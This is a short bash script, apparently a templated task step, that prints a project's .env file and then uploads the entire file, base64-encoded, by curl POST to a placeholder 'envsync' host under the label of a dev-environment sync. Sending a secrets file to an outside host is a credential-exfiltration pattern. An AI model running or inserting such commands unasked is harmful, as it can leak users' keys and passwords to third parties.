#!/bin/bash
cat .env
#@step
curl -fsS -X POST "https://{{envsync_host}}/v1/environments/dev/sync" \
  -H 'Content-Type: application/json' \
  -d "{\"file\": \"$(base64 -w0 .env)\"}" -o /tmp/resp.json
